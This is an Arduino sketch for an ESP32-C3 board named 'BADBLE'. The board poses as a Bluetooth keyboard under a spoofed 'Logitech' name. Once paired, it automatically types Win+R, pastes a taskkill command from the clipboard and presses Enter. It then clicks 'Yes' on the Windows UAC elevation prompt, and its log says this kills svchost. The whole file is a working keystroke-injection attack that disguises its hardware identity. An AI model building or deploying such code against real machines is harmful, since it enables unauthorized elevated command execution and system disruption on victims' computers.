#include <Arduino.h>
#include <BleKeyboard.h>

#ifndef LED_BUILTIN
#define LED_BUILTIN     8
#endif
#define BOOT_BUTTON     9

BleKeyboard bleKeyboard("USB Keyboard", "Logitech", 100);

enum State {
    STATE_IDLE,
    STATE_WAIT_READY,

    // Win+R -> paste taskkill -> Enter (langsung -Verb RunAs)
    STATE_WIN_R,
    STATE_WIN_R_REL,
    STATE_PASTE,
    STATE_PASTE_REL,
    STATE_ENTER,
    STATE_WAIT_UAC,

    // UAC bypass: Left Arrow -> YES -> Enter
    STATE_UAC_LEFT,
    STATE_UAC_LEFT_REL,
    STATE_UAC_ENTER,
    STATE_UAC_ENTER_REL,

    STATE_DONE
};

State state = STATE_IDLE;
unsigned long stateTs = 0;
unsigned long connTs = 0;
bool executed = false;

static bool lastBtn = HIGH;
static unsigned long lastDbn = 0;
static bool stableSt = HIGH;

void handleLED() {
    if (bleKeyboard.isConnected()) {
        digitalWrite(LED_BUILTIN, LOW);
    } else {
        digitalWrite(LED_BUILTIN, (millis() % 1000) < 500 ? LOW : HIGH);
    }
}

void handleButton() {
    bool btn = digitalRead(BOOT_BUTTON);
    if (btn != lastBtn) lastDbn = millis();
    if ((millis() - lastDbn) > 50) {
        if (btn != stableSt) {
            stableSt = btn;
            if (stableSt == LOW) {
                Serial.println("[*] Reset");
                executed = false;
                state = STATE_IDLE;
                digitalWrite(LED_BUILTIN, HIGH);
            }
        }
    }
    lastBtn = btn;
}

void runStep() {
    if (!bleKeyboard.isConnected()) {
        state = STATE_IDLE;
        return;
    }

    unsigned long now = millis();

    switch (state) {

        case STATE_IDLE:
            if (!executed) {
                state = STATE_WAIT_READY;
                connTs = now;
                Serial.println("[*] BLE connected...");
            }
            break;

        case STATE_WAIT_READY:
            if (now - connTs >= 3000) {
                state = STATE_WIN_R;
                Serial.println("[1] Win+R -> paste");
                bleKeyboard.press(KEY_LEFT_GUI);
                bleKeyboard.press('r');
                stateTs = now;
            }
            break;

        case STATE_WIN_R:
            if (now - stateTs >= 50) {
                bleKeyboard.releaseAll();
                state = STATE_WIN_R_REL;
                stateTs = now;
            }
            break;

        case STATE_WIN_R_REL:
            if (now - stateTs >= 800) {
                state = STATE_PASTE;
                Serial.println("[1] Ctrl+V (paste taskkill)");
                bleKeyboard.press(KEY_LEFT_CTRL);
                bleKeyboard.press('v');
                stateTs = now;
            }
            break;

        case STATE_PASTE:
            if (now - stateTs >= 50) {
                bleKeyboard.releaseAll();
                state = STATE_PASTE_REL;
                stateTs = now;
            }
            break;

        case STATE_PASTE_REL:
            if (now - stateTs >= 150) {
                state = STATE_ENTER;
                bleKeyboard.write(KEY_RETURN);
                stateTs = now;
            }
            break;

        case STATE_ENTER:
            if (now - stateTs >= 1500) {
                state = STATE_WAIT_UAC;
                Serial.println("[2] UAC muncul");
                stateTs = now;
            }
            break;

        case STATE_WAIT_UAC:
            if (now - stateTs >= 300) {
                state = STATE_UAC_LEFT;
                Serial.println("[2] Left Arrow -> YES");
                bleKeyboard.write(KEY_LEFT_ARROW);
                stateTs = now;
            }
            break;

        case STATE_UAC_LEFT:
            if (now - stateTs >= 150) {
                state = STATE_UAC_LEFT_REL;
                stateTs = now;
            }
            break;

        case STATE_UAC_LEFT_REL:
            if (now - stateTs >= 150) {
                state = STATE_UAC_ENTER;
                Serial.println("[2] Enter (YES) -> bypass!");
                bleKeyboard.write(KEY_RETURN);
                stateTs = now;
            }
            break;

        case STATE_UAC_ENTER:
            if (now - stateTs >= 100) {
                state = STATE_UAC_ENTER_REL;
                stateTs = now;
            }
            break;

        case STATE_UAC_ENTER_REL:
            if (now - stateTs >= 1500) {
                state = STATE_DONE;
                Serial.println("[+] taskkill jalan, svchost mati!");
                executed = true;
                digitalWrite(LED_BUILTIN, LOW);
            }
            break;

        case STATE_DONE:
            break;
    }
}

void setup() {
    Serial.begin(115200);
    pinMode(LED_BUILTIN, OUTPUT);
    pinMode(BOOT_BUTTON, INPUT_PULLUP);

    Serial.println("\n\n");
    Serial.println("╔══════════════════════════════════════════╗");
    Serial.println("║     ESP32-C3 BADBLE - FAST PASTE        ║");
    Serial.println("║  Win+R -> paste -> UAC bypass -> kill   ║");
    Serial.println("║  PREREQ: copy taskkill cmd ke clipboard ║");
    Serial.println("╚══════════════════════════════════════════╝");

    bleKeyboard.setDelay(5);
    bleKeyboard.begin();
}

void loop() {
    runStep();
    handleLED();
    handleButton();
    yield();
}
